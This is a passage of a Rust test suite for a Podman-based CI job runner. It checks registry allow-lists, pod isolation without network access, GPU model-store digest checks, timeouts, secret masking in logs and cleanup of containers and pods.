            .args(args)
            .env("GIT_AUTHOR_NAME", "forge-test")
            .env("GIT_AUTHOR_EMAIL", "forge-test@example.invalid")
            .env("GIT_COMMITTER_NAME", "forge-test")
            .env("GIT_COMMITTER_EMAIL", "forge-test@example.invalid")
            .output()
            .expect("git");
        assert!(out.status.success(), "{args:?}");
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    };
    std::fs::write(work.join(".forge-ci.yml"), definition("make")).expect("file");
    git(&["add", ".forge-ci.yml"]);
    git(&["commit", "-q", "-m", "synthetic"]);
    let sha = git(&["rev-parse", "HEAD"]);
    git(&["update-ref", "refs/forge/job", &sha]);
    let oid = forge_core::ObjectId::parse(&sha).expect("sha");
    let fetched = run(&plan.fetched(&work));
    assert!(fetched.ok(), "{fetched:?}");
    assert_eq!(String::from_utf8_lossy(&fetched.stdout).trim(), sha);
    let def = run(&plan.definition(&work, &oid));
    assert!(def.ok(), "{def:?}");
    assert_eq!(String::from_utf8_lossy(&def.stdout), definition("make"));
    let checkout = run(&plan.checkout(&work, &oid));
    assert!(checkout.ok(), "{checkout:?}");
}

/// Plan 21 G2: a job with `fetch_depth: 2` fetches its pipeline ref again
/// with `--depth=2` after the pinned definition is checked, and verifies
/// the commit again; a job without it fetches once with `--depth=1`.
#[test]
fn a_job_with_fetch_depth_fetches_again_with_that_depth() {
    let depths = |fake: &Fake| -> Vec<String> {
        fake.calls()
            .iter()
            .filter(|c| c.program_name() == "git" && subcommand(c) == "fetch")
            .flat_map(|c| c.argv().into_iter().filter(|a| a.starts_with("--depth")))
            .collect()
    };
    let def = definition("make").replace(
        "    timeout: 10m
",
        "    timeout: 10m
    fetch_depth: 2
",
    );
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(depths(&fake), ["--depth=1", "--depth=2"]);
    let verifies = fake
        .calls()
        .iter()
        .filter(|c| c.program_name() == "git" && subcommand(c) == "rev-parse")
        .count();
    assert_eq!(verifies, 2, "the commit is verified after each fetch");
    let log = forge.logs.lock().unwrap().concat();
    assert!(log.contains("fetching 2 commit(s) of history"), "{log}");

    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(depths(&fake), ["--depth=1"], "default_depth_is_one");
}

/// Plan 21 G2: a definition whose `fetch_depth` is out of range never runs
/// (the runner's own lint of the pinned file: FG-CI-0008).
#[test]
fn a_fetch_depth_out_of_range_runs_nothing() {
    let def = definition("make").replace(
        "    timeout: 10m
",
        "    timeout: 10m
    fetch_depth: 51
",
    );
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    assert_eq!(out.result, JobResult::Failed);
    assert_eq!(
        out.error.expect("failed").code(),
        ErrorCode::JobDefinitionMismatch
    );
    assert!(!fake
        .calls()
        .iter()
        .any(|c| c.program_name() == "podman" && subcommand(c) == "create"));
}

/// M4 C4 review: an image outside the configured registries is refused
/// before any git call, pull or container (FG-CI-0011).
#[test]
fn an_image_outside_the_allowed_registries_is_refused_before_any_call() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Exit(0));
    let s = setup(&fake);
    let forge = Forge::default();
    for image in [
        format!("docker.io/library/alpine@sha256:{}", "a".repeat(64)),
        // A look-alike host: the prefix ends at a `/`.
        format!("registry.internal.evil.test/rust@sha256:{}", "a".repeat(64)),
    ] {
        let mut c = claim(7, "fgj_7_secret", &def);
        c.image = image.clone(); // clone: the assertion names it
        let out = run(&s, &c, &forge);
        assert_eq!(out.result, JobResult::Failed);
        let err = out.error.expect("refused");
        assert_eq!(err.code(), ErrorCode::JobImageNotAllowed, "{image}");
        assert!(fake.calls().is_empty(), "{:?}", fake.calls());
    }
    let logs = forge.logs.lock().unwrap().join("");
    assert!(logs.contains("FG-CI-0011"), "{logs}");
}

/// M4 C4 review: a job whose work directory grew past
/// `work_dir_max_bytes` fails (FG-CI-0012) and the directory is wiped;
/// within the bound (or unbounded) the same job succeeds.
#[test]
fn a_work_directory_past_its_bound_fails_the_job_and_is_wiped() {
    let def = definition("make");
    let fake = Fake::new(&def, Podman::Litter);
    let mut s = setup(&fake);
    s.exec.work_dir_max_bytes = Some(0);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Failed);
    let err = out.error.expect("too large");
    assert_eq!(err.code(), ErrorCode::JobWorkspaceTooLarge);
    assert!(err
        .context()
        .iter()
        .any(|(k, v)| *k == "limit_bytes" && v == "0"));
    assert!(s.exec.workspace.is_clean());
    let logs = forge.logs.lock().unwrap().join("");
    assert!(logs.contains("FG-CI-0012"), "{logs}");
    s.exec.work_dir_max_bytes = Some(1 << 20);
    let out = run(&s, &claim(8, "fgj_8_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
}

/// M4 C4 review: a shutdown (SIGTERM / Ctrl-C) during a job stops it,
/// kills and removes its container, reports it and ends the loop.
#[test]
fn a_shutdown_kills_and_removes_the_running_container() {
    let def = definition("sleep 100000");
    let fake = Fake::new(&def, Podman::UntilStopped);
    let s = setup(&fake);
    let forge = Arc::new(Forge::default());
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let shutdown = Arc::new(AtomicBool::new(false));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_secs(30),
        shutdown: Arc::clone(&shutdown),
    };
    let signal = {
        let (fake, shutdown) = (Arc::clone(&fake), Arc::clone(&shutdown));
        std::thread::spawn(move || {
            // The signal arrives once the container is running.
            let until = std::time::Instant::now() + Duration::from_secs(20);
            while fake.by("podman", "start").is_empty() {
                assert!(std::time::Instant::now() < until, "never started");
                std::thread::sleep(Duration::from_millis(20));
            }
            shutdown.store(true, std::sync::atomic::Ordering::SeqCst);
        })
    };
    let started = std::time::Instant::now();
    runner.run_forever().expect("a clean stop");
    signal.join().expect("signal thread");
    assert!(started.elapsed() < Duration::from_secs(15));
    let order: Vec<String> = fake
        .calls()
        .iter()
        .filter(|c| c.program_name() == "podman")
        .map(subcommand)
        .collect();
    assert_eq!(order, ["create", "start", "kill", "rm"]);
    assert_eq!(
        forge.completed.lock().unwrap().as_slice(),
        [(7, JobResult::Failed, None)]
    );
    assert!(runner.exec.workspace.is_clean());
}

/// M4 C4 review: at startup every container a crashed run left
/// (`forge-job-<job>-<attempt>`) is removed; another name is left alone.
#[test]
fn stale_job_containers_are_removed_at_startup() {
    let def = definition("make");
    let fake = Arc::new(Fake {
        ps: "forge-job-7-1\nforge-job-12-3\nforge-job-x\nforge-job-7-1-svc-db\n".to_owned(),
        pods: "forge-job-7-1\nforge-job-9-2\nother-pod\n".to_owned(),
        service_fails: ServiceFails::No,
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    assert_eq!(s.exec.remove_stale_containers().expect("removed"), 4);
    let ps = fake.by("podman", "ps");
    assert_eq!(ps.len(), 1);
    assert_eq!(
        ps[0].argv(),
        [
            "ps",
            "--all",
            "--filter=name=^forge-job-",
            "--format={{.Names}}"
        ]
    );
    let removed: Vec<Vec<String>> = fake.by("podman", "rm").iter().map(Cmd::argv).collect();
    assert_eq!(
        removed,
        [
            ["rm", "--force", "--ignore", "--", "forge-job-7-1"],
            ["rm", "--force", "--ignore", "--", "forge-job-12-3"],
        ]
    );
    // Plan 14 C5s: the job pods too (their service containers go with
    // them); another pod is left alone.
    let pods: Vec<Vec<String>> = fake.by("podman", "pod rm").iter().map(Cmd::argv).collect();
    assert_eq!(
        pods,
        [
            [
                "pod",
                "rm",
                "--force",
                "--ignore",
                "--time=0",
                "--",
                "forge-job-7-1"
            ],
            [
                "pod",
                "rm",
                "--force",
                "--ignore",
                "--time=0",
                "--",
                "forge-job-9-2"
            ],
        ]
    );
    assert_eq!(
        fake.by("podman", "pod ps")[0].argv(),
        [
            "pod",
            "ps",
            "--filter=name=^forge-job-",
            "--format={{.Name}}"
        ]
    );
}

// ── services (plan 14 C5s) ──────────────────────────────────────────────

fn pg_image() -> String {
    format!("registry.internal/postgres@sha256:{}", "c".repeat(64))
}

/// [`definition`] with one PostgreSQL service `db`.
fn definition_with_db(script: &str, service_image: &str) -> String {
    format!(
        "{}    services:\n      - name: db\n        image: {service_image}\n        user: \"999:999\"\n        env:\n          POSTGRES_PASSWORD: test\n        tmpfs: [/var/run/postgresql]\n",
        definition(script)
    )
}

fn fake_with(def: &str, podman: Podman, service_fails: ServiceFails) -> Arc<Fake> {
    Arc::new(Fake {
        service_fails,
        ..Fake::base(def, podman)
    })
}

fn podman_order(fake: &Fake) -> Vec<String> {
    fake.calls()
        .iter()
        .filter(|c| c.program_name() == "podman")
        .map(subcommand)
        .collect()
}

fn has_context(e: &forge_errors::ForgeError, key: &str, value: &str) -> bool {
    e.context().iter().any(|(k, v)| *k == key && v == value)
}

const POD_RM: [&str; 7] = [
    "pod",
    "rm",
    "--force",
    "--ignore",
    "--time=0",
    "--",
    "forge-job-7-1",
];

/// The pod has no network; the service starts in it before the job,
/// detached; the job joins the pod; on success no service log is copied and
/// the pod is removed.
#[test]
fn a_job_with_services_runs_in_a_pod_without_network() {
    let def = definition_with_db("pg_isready -h 127.0.0.1", &pg_image());
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(
        podman_order(&fake),
        [
            "pod create",
            "create",
            "start",
            "create",
            "start",
            "rm",
            "pod rm"
        ]
    );
    let pod = &fake.by("podman", "pod create")[0];
    assert_eq!(
        pod.argv(),
        [
            "pod",
            "create",
            "--name=forge-job-7-1",
            "--network=none",
            "--share=net",
            "--memory=4g",
            "--memory-swap=4g"
        ]
    );
    let creates = fake.by("podman", "create");
    let (svc, job) = (creates[0].argv(), creates[1].argv());
    for flag in [
        "--pod=forge-job-7-1",
        "--name=forge-job-7-1-svc-db",
        "--read-only",
        "--cap-drop=all",
        "--security-opt=no-new-privileges",
        "--user=999:999",
        "--env=POSTGRES_PASSWORD=test",
        "--tmpfs=/var/run/postgresql:rw,nosuid,nodev,size=1g,mode=1777",
    ] {
        assert!(svc.iter().any(|a| a == flag), "{flag}: {svc:?}");
    }
    assert_eq!(svc.last().map(String::as_str), Some(pg_image().as_str()));
    assert!(job.iter().any(|a| a == "--pod=forge-job-7-1"), "{job:?}");
    assert!(job.iter().all(|a| !a.starts_with("--network")), "{job:?}");
    assert_eq!(
        fake.by("podman", "start")[0].argv(),
        ["start", "--", "forge-job-7-1-svc-db"]
    );
    assert_eq!(fake.by("podman", "pod rm")[0].argv(), POD_RM);
    assert!(fake.by("podman", "logs").is_empty());
    // A job without services has no pod at all.
    let plain = definition("make");
    let fake = Fake::new(&plain, Podman::Exit(0));
    let s = setup(&fake);
    run(&s, &claim(8, "fgj_8_secret", &plain), &Forge::default());
    assert_eq!(podman_order(&fake), ["create", "start", "rm"]);
}

/// FG-CI-0014: a pod or a service Podman could not create or start fails
/// the job before its container; the pod is removed on every path, and the
/// service's log tail is in the job log.
#[test]
fn a_service_that_fails_to_start_fails_the_job_and_its_pod_is_removed() {
    let def = definition_with_db("make", &pg_image());
    for (fails, reason, step) in [
        (ServiceFails::Create, "service_start", Some("create")),
        (ServiceFails::Start, "service_start", Some("start")),
        (ServiceFails::PodCreate, "pod_create", None),
    ] {
        let fake = fake_with(&def, Podman::Exit(0), fails);
        let s = setup(&fake);
        let forge = Forge::default();
        let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
        assert_eq!(out.result, JobResult::Failed);
        let err = out.error.expect("service failed");
        assert_eq!(err.code(), ErrorCode::ServiceStartFailed, "{reason}");
        assert!(has_context(&err, "reason", reason), "{err:?}");
        if let Some(step) = step {
            assert!(has_context(&err, "service", "db"), "{err:?}");
            assert!(has_context(&err, "step", step), "{err:?}");
            assert!(err
                .context()
                .iter()
                .any(|(k, v)| *k == "podman_stderr" && v.starts_with("Error:")));
            // A service that was never created has no log to read.
            let reads = usize::from(step == "start");
            assert_eq!(fake.by("podman", "logs").len(), reads, "{step}");
        } else {
            assert!(fake.by("podman", "logs").is_empty());
        }
        // The job's container never got created.
        assert!(fake
            .by("podman", "create")
            .iter()
            .all(|c| c.argv().iter().any(|a| a.contains("-svc-"))));
        assert_eq!(fake.by("podman", "pod rm").len(), 1, "{reason}");
        assert_eq!(
            podman_order(&fake).last().map(String::as_str),
            Some("pod rm")
        );
        assert!(s.exec.workspace.is_clean());
        let logs = forge.logs.lock().unwrap().join("");
        assert!(logs.contains("FG-CI-0014"), "{logs}");
    }
}

/// A failed job gets the end of each service's log, prefixed and masked
/// like its own output; then the pod is removed.
#[test]
fn a_failed_job_gets_the_service_log_tail_masked() {
    let def = definition_with_db("exit 3", &pg_image());
    let fake = fake_with(&def, Podman::Exit(3), ServiceFails::No);
    let s = setup(&fake);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.exit_code, Some(3));
    assert_eq!(
        fake.by("podman", "logs")[0].argv(),
        ["logs", "--tail=50", "--", "forge-job-7-1-svc-db"]
    );
    let logs = forge.logs.lock().unwrap().join("");
    assert!(
        logs.contains("[service db] FATAL: data directory not writable"),
        "{logs}"
    );
    assert!(
        logs.contains("[service db] LOG: starting [masked]"),
        "{logs}"
    );
    assert!(!logs.contains("fgj_7_secret"), "{logs}");
    // Logs before the removal.
    assert_eq!(
        podman_order(&fake),
        [
            "pod create",
            "create",
            "start",
            "create",
            "start",
            "logs",
            "rm",
            "pod rm"
        ]
    );
}

/// A timeout with services: the job container killed, the service logs
/// copied, the container and the pod removed.
#[test]
fn a_job_with_services_past_its_timeout_removes_its_pod() {
    let def = definition_with_db("sleep 100000", &pg_image());
    let fake = fake_with(&def, Podman::TimedOut, ServiceFails::No);
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    assert_eq!(out.error.expect("timed out").code(), ErrorCode::JobTimedOut);
    let order = podman_order(&fake);
    assert_eq!(&order[order.len() - 4..], ["kill", "logs", "rm", "pod rm"]);
    assert!(s.exec.workspace.is_clean());
}

/// A service image outside `image_registries` is FG-CI-0011 naming the
/// service, before any Podman call.
#[test]
fn a_service_image_outside_the_allowed_registries_is_refused() {
    let evil = format!("docker.io/library/postgres@sha256:{}", "c".repeat(64));
    let def = definition_with_db("make", &evil);
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    let err = out.error.expect("refused");
    assert_eq!(err.code(), ErrorCode::JobImageNotAllowed);
    assert!(has_context(&err, "service", "db"), "{err:?}");
    assert!(podman_order(&fake).is_empty(), "{:?}", fake.calls());
    assert!(s.exec.workspace.is_clean());
}

// ── the GPU runner (plan 17 P17-1) ──────────────────────────────────────

fn ollama_image() -> String {
    format!("registry.internal/ollama@sha256:{}", "d".repeat(64))
}

/// [`definition`] tagged `gpu-eval` with a GPU service `ollama` and a plain
/// service `db`.
fn gpu_definition() -> String {
    format!(
        "{}    tags: [gpu-eval]\n    services:\n      - name: ollama\n        image: {}\n        gpu: true\n      - name: db\n        image: {}\n",
        definition("./bench.sh"),
        ollama_image(),
        pg_image()
    )
}

/// A model store of one file and its manifest, under `dir`; the runner's
/// own files allowed (a temporary directory is the test user's).
fn model_store(dir: &std::path::Path) -> crate::gpu::ModelStore {
    std::fs::create_dir_all(dir).unwrap();
    std::fs::write(dir.join("model.bin"), b"weights").unwrap();
    let manifest = format!("{}  model.bin\n", hash("weights"));
    std::fs::write(dir.join(crate::gpu::MANIFEST), &manifest).unwrap();
    crate::gpu::ModelStore {
        refuse_own_files: false,
        check_ancestors: false,
        ..crate::gpu::ModelStore::new(dir.to_path_buf(), "/models".to_owned(), hash(&manifest))
    }
}

fn gpu_setup(fake: &Arc<Fake>, store: &std::path::Path) -> Setup {
    let mut s = setup(fake);
    s.exec.gpu_eval = Some(crate::gpu::GpuEval {
        devices: vec!["nvidia.com/gpu=all".to_owned()],
        model_store: Some(model_store(store)),
    });
    s
}

/// FG-CI-0029: a service asks for the GPU on a runner whose host has none
/// (not the `gpu-eval` runner): the job fails before any container, pod or
/// checkout — never a run without it.
#[test]
fn gpu_denied_on_untagged_runner() {
    let def = gpu_definition();
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let s = setup(&fake);
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    assert_eq!(out.result, JobResult::Failed);
    let err = out.error.expect("refused");
    assert_eq!(err.code(), ErrorCode::GpuUnavailable);
    assert!(has_context(&err, "reason", "runner_without_gpu"), "{err:?}");
    assert!(podman_order(&fake).is_empty(), "{:?}", fake.calls());
    assert!(fake.by("git", "checkout").is_empty());
    assert!(s.exec.workspace.is_clean());
    // The same runner runs a job whose services do not ask, as before.
    let plain = definition_with_db("make", &pg_image());
    let fake = fake_with(&plain, Podman::Exit(0), ServiceFails::No);
    let s = setup(&fake);
    let out = run(&s, &claim(8, "fgj_8_secret", &plain), &Forge::default());
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
}

/// On the GPU runner only the service that asked gets the CDI device and
/// the read-only model store; the job's container and the other service get
/// neither, and the pod keeps `--network=none`.
#[test]
fn job_container_has_no_gpu() {
    let def = gpu_definition();
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let dir = tempfile::tempdir().unwrap();
    let store = dir.path().join("models");
    let s = gpu_setup(&fake, &store);
    let forge = Forge::default();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    assert_eq!(out.result, JobResult::Succeeded, "{:?}", out.error);
    assert_eq!(
        podman_order(&fake),
        [
            "pod create",
            "create",
            "start",
            "create",
            "start",
            "create",
            "start",
            "rm",
            "pod rm"
        ]
    );
    assert!(fake.by("podman", "pod create")[0]
        .argv()
        .iter()
        .any(|a| a == "--network=none"));
    let creates = fake.by("podman", "create");
    let (ollama, db, job) = (creates[0].argv(), creates[1].argv(), creates[2].argv());
    assert!(ollama
        .iter()
        .any(|a| a == "--name=forge-job-7-1-svc-ollama"));
    let volume = format!(
        "--volume={}:/models:ro,nosuid,nodev,noexec",
        store.to_string_lossy()
    );
    for flag in ["--device=nvidia.com/gpu=all", volume.as_str()] {
        assert!(ollama.iter().any(|a| a == flag), "{flag}: {ollama:?}");
    }
    for argv in [&db, &job] {
        assert!(
            argv.iter().all(|a| !a.starts_with("--device")
                && !a.contains(":/models")
                && !a.starts_with("--network")),
            "{argv:?}"
        );
    }
    assert!(job.iter().any(|a| a == "--pod=forge-job-7-1"), "{job:?}");
    assert!(job.iter().any(|a| a == "--entrypoint=/bin/sh"), "{job:?}");
    let log = forge.logs.lock().unwrap().concat();
    assert!(log.contains("model store verified: 1 file(s)"), "{log}");
}

/// FG-CI-0030: a model store that differs from its digests fails the job
/// before any pod or container (the service never sees it).
#[test]
fn a_changed_model_store_fails_the_job_before_any_container() {
    let def = gpu_definition();
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let dir = tempfile::tempdir().unwrap();
    let store = dir.path().join("models");
    let s = gpu_setup(&fake, &store);
    std::fs::write(store.join("model.bin"), b"poisoned").unwrap();
    let out = run(&s, &claim(7, "fgj_7_secret", &def), &Forge::default());
    let err = out.error.expect("refused");
    assert_eq!(err.code(), ErrorCode::ModelStoreUnverified);
    assert!(has_context(&err, "reason", "file_digest"), "{err:?}");
    assert!(podman_order(&fake).is_empty(), "{:?}", fake.calls());
    assert!(s.exec.workspace.is_clean());
}

/// A shutdown during a job with services: the job container killed and
/// removed, then its pod.
#[test]
fn a_shutdown_removes_the_pod_of_a_job_with_services() {
    let def = definition_with_db("sleep 100000", &pg_image());
    let fake = fake_with(&def, Podman::UntilStopped, ServiceFails::No);
    let s = setup(&fake);
    let forge = Arc::new(Forge::default());
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let shutdown = Arc::new(AtomicBool::new(false));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_secs(30),
        shutdown: Arc::clone(&shutdown),
    };
    let signal = {
        let (fake, shutdown) = (Arc::clone(&fake), Arc::clone(&shutdown));
        std::thread::spawn(move || {
            let until = std::time::Instant::now() + Duration::from_secs(20);
            // The job's own start (the service's came first).
            while fake.by("podman", "start").len() < 2 {
                assert!(std::time::Instant::now() < until, "never started");
                std::thread::sleep(Duration::from_millis(20));
            }
            shutdown.store(true, Ordering::SeqCst);
        })
    };
    runner.run_forever().expect("a clean stop");
    signal.join().expect("signal thread");
    // Stopped: no service log is read (review); the pod is still removed.
    let order = podman_order(&fake);
    assert_eq!(&order[order.len() - 3..], ["kill", "rm", "pod rm"]);
    assert!(fake.by("podman", "logs").is_empty());
    assert_eq!(
        forge.completed.lock().unwrap().as_slice(),
        [(7, JobResult::Failed, None)]
    );
    assert!(runner.exec.workspace.is_clean());
}

/// Real rootless Podman (plan 14 C5s): a PostgreSQL service in the job's
/// pod is reached from the job over 127.0.0.1, the job still has no route
/// out, and the pod and its containers are gone afterwards.
#[test]
#[ignore = "needs a Linux host with rootless Podman and FORGE_RUNNER_TEST_PG_IMAGE (postgres:16 pinned by digest) pullable; run on the runner host with --run-ignored"]
fn a_real_postgres_service_is_reached_over_loopback_and_nothing_leaks() {
    use crate::process::SystemRunner;
    let image = std::env::var("FORGE_RUNNER_TEST_PG_IMAGE").expect("FORGE_RUNNER_TEST_PG_IMAGE");
    let dir = tempfile::tempdir().expect("dir");
    let work = dir.path().join("work");
    let script = dir.path().join("script");
    std::fs::create_dir_all(&work).expect("work");
    std::fs::create_dir_all(&script).expect("script");
    std::fs::write(
        script.join("script.sh"),
        "i=0\nuntil pg_isready -q -h 127.0.0.1; do i=$((i+1)); [ $i -lt 60 ]; sleep 1; done\n\
         PGPASSWORD=test psql -h 127.0.0.1 -U postgres -tAc 'select 40 + 2' > /workspace/answer\n\
         ! getent hosts registry\n\
         ! pg_isready -q -t 3 -h 192.0.2.1\n\
         [ \"$(awk 'NR > 2 { print $1 }' /proc/net/dev)\" = lo: ]\n\
         [ \"$(ls /proc | grep -cE '^[0-9]+$')\" -lt 20 ]\n",
    )
    .expect("script");
    let conf = crate::isolation::write_containers_conf(&dir.path().join("podman")).expect("conf");
    let plan =
        PodmanPlan::new(PathBuf::from("podman"), Limits::default()).with_containers_conf(conf);
    let run = |cmd: &Cmd| {
        SystemRunner
            .run(cmd, Duration::from_secs(300), &|| false, &mut |_| {})
            .expect("podman")
    };
    let pod = "forge-job-test-2";
    let svc = "forge-job-test-2-svc-db";
    let env = vec![
        ("POSTGRES_PASSWORD".to_owned(), "test".to_owned()),
        (
            "PGDATA".to_owned(),
            "/var/lib/postgresql/data/pgdata".to_owned(),
        ),
    ];
    let tmpfs = vec![
        "/var/lib/postgresql/data".to_owned(),
        "/var/run/postgresql".to_owned(),
    ];
    let steps = || -> Result<(), String> {
        let ran = run(&plan.pod_create(pod));
        if !ran.ok() {
            return Err(format!("pod create: {ran:?}"));
        }
        let ran = run(&plan.service_create(&crate::podman::ServiceContainer {
            pod,
            name: svc,
            image: &image,
            env: &env,
            user: Some("999:999"),
            tmpfs: &tmpfs,
            gpu: None,
        }));
        if !ran.ok() {
            return Err(format!("service create: {ran:?}"));
        }
        let ran = run(&plan.service_start(svc));
        if !ran.ok() {
            return Err(format!("service start: {ran:?}"));
        }
        let ran = run(&plan.create(&crate::podman::Container {
            name: pod,
            image: &image,
            work: &work,
            script_dir: &script,
            job_id: 2,
            pipeline_id: 2,
            project_id: 2,
            sha: SHA,
            pod: Some(pod),
            env_file: None,
            hook_test_part: None,
        }));
        if !ran.ok() {
            return Err(format!("job create: {ran:?}"));
        }
        let mut output = Vec::new();
        let ran = SystemRunner
            .run(
                &plan.start(pod),
                Duration::from_secs(300),
                &|| false,
                &mut |b| output.extend_from_slice(b),
            )
            .expect("start");
        if !ran.ok() {
            let mut logs = Vec::new();
            let _ = SystemRunner.run(
                &plan.logs_tail(svc),
                Duration::from_secs(60),
                &|| false,
                &mut |b| logs.extend_from_slice(b),
            );
            return Err(format!(
                "job: {ran:?}\n{}\nservice:\n{}",
                String::from_utf8_lossy(&output),
                String::from_utf8_lossy(&logs)
            ));
        }
        // The job's container shares the pod's name (Podman keeps pod and
        // container names apart) and ran in it.
        let state = run(&plan.state(pod));
        if String::from_utf8_lossy(&state.stdout).trim() != "exited 0" {
            return Err(format!("the job container {pod}: {state:?}"));
        }
        // The pod's infra container runs the locally built pause image (no
        // pull, no `--infra-image`).
        let infra = run(&plan.pod_infra(pod));
        let infra_id = String::from_utf8_lossy(&infra.stdout).trim().to_owned();
        let image = run(&Cmd::new("podman")
            .arg("inspect")
            .arg("--type=container")
            .arg("--format={{.ImageName}}")
            .arg("--")
            .arg(&infra_id)
            .captured());
        let image = String::from_utf8_lossy(&image.stdout).trim().to_owned();
        if !image.starts_with("localhost/podman-pause:") {
            return Err(format!("infra image {image:?} ({infra:?})"));
        }
        Ok(())
    };
    let result = steps();
    let removed = run(&plan.pod_remove(pod));
    result.expect("the job reached its service");
    assert!(removed.ok(), "{removed:?}");
    assert_eq!(
        std::fs::read_to_string(work.join("answer"))
            .expect("answer")
            .trim(),
        "42"
    );
    // Nothing is left: no pod, no container.
    let pods = run(&plan.stale_pods());
    assert!(
        !String::from_utf8_lossy(&pods.stdout).contains(pod),
        "{pods:?}"
    );
    let containers = run(&plan.stale());
    assert!(
        !String::from_utf8_lossy(&containers.stdout).contains("forge-job-test-2"),
        "{containers:?}"
    );
}

/// Review: one deadline for the whole container phase. Steps that each fit
/// the job's timeout but together pass it fail with FG-CI-0010, and the pod
/// is still removed.
#[test]
fn setup_steps_share_one_deadline_and_time_out_together() {
    let def = definition_with_db("make", &pg_image()).replace("timeout: 10m", "timeout: 1s");
    let mut job = claim(7, "fgj_7_secret", &def);
    job.timeout_s = 1;
    // pod create, the service's create and start: 3 x 400 ms > 1 s.
    let fake = Arc::new(Fake {
        delay: Duration::from_millis(400),
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    let out = run(&s, &job, &Forge::default());
    assert_eq!(out.error.expect("timed out").code(), ErrorCode::JobTimedOut);
    assert_eq!(
        podman_order(&fake),
        ["pod create", "create", "start", "logs", "pod rm"]
    );
    // Without services: the job's create and start share it too.
    let plain = definition("make").replace("timeout: 10m", "timeout: 1s");
    let mut job = claim(8, "fgj_8_secret", &plain);
    job.timeout_s = 1;
    let fake = Arc::new(Fake {
        delay: Duration::from_millis(600),
        ..Fake::base(&plain, Podman::Exit(0))
    });
    let s = setup(&fake);
    let out = run(&s, &job, &Forge::default());
    assert_eq!(out.error.expect("timed out").code(), ErrorCode::JobTimedOut);
    assert_eq!(podman_order(&fake), ["create", "start", "kill", "rm"]);
}

/// Review: a pod that cannot be removed is retried once, then the runner
/// treats it like a dirty work directory (it takes no further job).
#[test]
fn a_pod_that_cannot_be_removed_stops_the_runner_like_a_dirty_workspace() {
    let def = definition_with_db("make", &pg_image());
    let fake = Arc::new(Fake {
        pod_rm_fails: true,
        ..Fake::base(&def, Podman::Exit(0))
    });
    let s = setup(&fake);
    let forge = Arc::new(Forge::default());
    forge
        .claims
        .lock()
        .unwrap()
        .push(claim(7, "fgj_7_secret", &def));
    let runner = Runner {
        api: Arc::clone(&forge) as Arc<dyn RunnerApi>,
        exec: s.exec,
        heartbeat_every: Duration::from_secs(30),
        shutdown: Arc::new(AtomicBool::new(false)),
    };
    let err = runner.run_forever().expect_err("the runner stops");
    assert_eq!(err.code(), ErrorCode::ContainerStartFailed);
    assert!(has_context(&err, "reason", "workspace_dirty"), "{err:?}");
    assert_eq!(fake.by("podman", "pod rm").len(), 2);
    // The job itself succeeded and was reported.
    assert_eq!(
        forge.completed.lock().unwrap().as_slice(),
        [(7, JobResult::Succeeded, Some(0))]
    );
    // One retry that works: nothing is dirty.
    let fake = fake_with(&def, Podman::Exit(0), ServiceFails::No);
    let s = setup(&fake);
    let out = run(&s, &claim(8, "fgj_8_secret", &def), &Forge::default());
    assert!(!out.workspace_dirty);
}

/// Review: the job log gets the END of a long service log; a service log
/// that does not exist is not reported as unreadable.
#[test]
fn a_service_log_keeps_its_tail_and_a_missing_container_is_quiet() {
    let def = definition_with_db("exit 3", &pg_image());
    let mut long = b"FIRST-LINE\n".to_vec();
    long.extend(std::iter::repeat_n(b'x', 100 * 1024));
    long.extend_from_slice(b"\nLAST-LINE\n");
    let fake = Arc::new(Fake {
        service_log: Some(long),
        ..Fake::base(&def, Podman::Exit(3))
    });
    let s = setup(&fake);
    let forge = Forge::default();
    run(&s, &claim(7, "fgj_7_secret", &def), &forge);
    let logs = forge.logs.lock().unwrap().join("");
    assert!(logs.contains("[service db] LAST-LINE"), "the tail is kept");
    assert!(!logs.contains("FIRST-LINE"), "the head is dropped");
    let fake = Arc::new(Fake {
        service_log: None,
        ..Fake::base(&def, Podman::Exit(3))
    });
    let s = setup(&fake);
    let forge = Forge::default();
    run(&s, &claim(8, "fgj_8_secret", &def), &forge);
    let logs = forge.logs.lock().unwrap().join("");
